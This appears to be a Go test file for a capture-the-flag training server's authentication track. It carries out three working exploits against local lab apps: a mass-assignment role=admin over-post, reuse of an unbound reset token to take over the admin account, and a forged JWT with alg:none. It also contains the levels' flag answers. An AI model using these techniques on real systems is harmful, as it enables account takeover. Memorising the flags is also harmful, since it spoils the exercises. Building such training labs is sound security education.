package server

import (
	"io"
	"net/http"
	"net/http/cookiejar"
	"net/url"
	"strings"
	"testing"
)

func TestAuthTrackIsLiveWithThreeApps(t *testing.T) {
	ts, c := newTestServer(t)
	body := getBody(t, c, ts.URL+"/api/tracks/auth")
	for _, want := range []string{`"auth-privesc"`, `"auth-reset"`, `"auth-jwt"`, `"status": "live"`} {
		if !strings.Contains(body, want) && !strings.Contains(body, strings.ReplaceAll(want, ": ", ":")) {
			t.Errorf("auth track listing missing %q\n%s", want, body)
		}
	}
}

func TestMassAssignmentBecomesAdmin(t *testing.T) {
	ts, c := newTestServer(t)
	// Over-post a role field the form never exposes.
	acct := postForm(t, c, ts.URL+"/apps/auth-privesc/register", url.Values{
		"username": {"mallory"}, "password": {"pw"}, "extra": {"role=admin"},
	})
	if !strings.Contains(acct, "FLAG{m4ss_4ss1gn_r0le_4dm1n}") {
		t.Fatalf("role=admin signup did not become admin:\n%s", acct)
	}

	// A normal signup (no role field) must stay a member and see no flag.
	jar2, _ := cookiejar.New(nil)
	c2 := &http.Client{Jar: jar2}
	plain := postForm(t, c2, ts.URL+"/apps/auth-privesc/register", url.Values{
		"username": {"bob"}, "password": {"pw"},
	})
	if strings.Contains(plain, "FLAG{") {
		t.Fatalf("a plain member signup unexpectedly saw the flag:\n%s", plain)
	}
}

func TestResetTokenNotBoundToUser(t *testing.T) {
	ts, c := newTestServer(t)
	// Request a reset for your own account; the response reveals a valid token.
	issued := postForm(t, c, ts.URL+"/apps/auth-reset/forgot", url.Values{"username": {"you"}})
	i := strings.Index(issued, "token=")
	if i < 0 {
		t.Fatalf("no reset token issued:\n%s", issued)
	}
	token := issued[i+len("token="):]
	if j := strings.IndexAny(token, "\"< &"); j >= 0 {
		token = token[:j]
	}
	token = strings.TrimSpace(token)
	if token == "" {
		t.Fatalf("empty reset token parsed from:\n%s", issued)
	}

	// Reuse that token to reset a different account: admin.
	postForm(t, c, ts.URL+"/apps/auth-reset/reset", url.Values{
		"user": {"admin"}, "token": {token}, "password": {"pwned123"},
	})

	// Now log in as admin with the password we just set.
	jar2, _ := cookiejar.New(nil)
	c2 := &http.Client{Jar: jar2}
	acct := postForm(t, c2, ts.URL+"/apps/auth-reset/login", url.Values{
		"username": {"admin"}, "password": {"pwned123"},
	})
	if !strings.Contains(acct, "FLAG{r3s3t_t0k3n_n0t_b0und}") {
		t.Fatalf("admin takeover via unbound reset token failed:\n%s", acct)
	}
}

func TestJWTNoneForgeryReachesAdmin(t *testing.T) {
	ts, c := newTestServer(t)
	// Visiting the account page issues a signed user token.
	getBody(t, c, ts.URL+"/apps/auth-jwt/")
	// As a plain user the admin area must refuse and show no flag.
	if a := getBody(t, c, ts.URL+"/apps/auth-jwt/admin"); strings.Contains(a, "FLAG{") {
		t.Fatalf("admin area leaked the flag to a normal user:\n%s", a)
	}
	// Forge an alg:none token claiming role admin and apply it as our session.
	forged := "eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJ1c2VyIiwicm9sZSI6ImFkbWluIn0."
	postForm(t, c, ts.URL+"/apps/auth-jwt/apply", url.Values{"token": {forged}})
	admin := getBody(t, c, ts.URL+"/apps/auth-jwt/admin")
	if !strings.Contains(admin, "FLAG{jwt_4lg_n0ne_f0rg3ry}") {
		t.Fatalf("forged alg:none token did not reach the admin flag:\n%s", admin)
	}
}

func TestFlagCaptureSolvesAuthLevels(t *testing.T) {
	ts, c := newTestServer(t)
	cases := map[string]string{
		"auth-privesc": "FLAG{m4ss_4ss1gn_r0le_4dm1n}",
		"auth-reset":   "FLAG{r3s3t_t0k3n_n0t_b0und}",
		"auth-jwt":     "FLAG{jwt_4lg_n0ne_f0rg3ry}",
	}
	for id, flag := range cases {
		resp, err := c.Post(ts.URL+"/api/levels/"+id+"/flag", "application/json",
			strings.NewReader(`{"flag":"`+flag+`"}`))
		if err != nil {
			t.Fatalf("capture %s: %v", id, err)
		}
		b, _ := io.ReadAll(resp.Body)
		resp.Body.Close()
		if !strings.Contains(string(b), `"correct":true`) {
			t.Errorf("flag for %s not accepted: %s", id, b)
		}
	}
}

func TestAuthPrivescResetClearsAccounts(t *testing.T) {
	ts, c := newTestServer(t)
	postForm(t, c, ts.URL+"/apps/auth-privesc/register", url.Values{
		"username": {"temp"}, "password": {"pw"}, "extra": {"role=admin"},
	})
	resp, err := c.Post(ts.URL+"/api/apps/auth-privesc/reset", "application/json", nil)
	if err != nil {
		t.Fatalf("reset: %v", err)
	}
	resp.Body.Close()
	// After reset the username is free again, so the same signup works afresh.
	jar2, _ := cookiejar.New(nil)
	c2 := &http.Client{Jar: jar2}
	again := postForm(t, c2, ts.URL+"/apps/auth-privesc/register", url.Values{
		"username": {"temp"}, "password": {"pw"},
	})
	if strings.Contains(again, "That username is taken") {
		t.Fatalf("reset did not clear registered accounts:\n%s", again)
	}
}
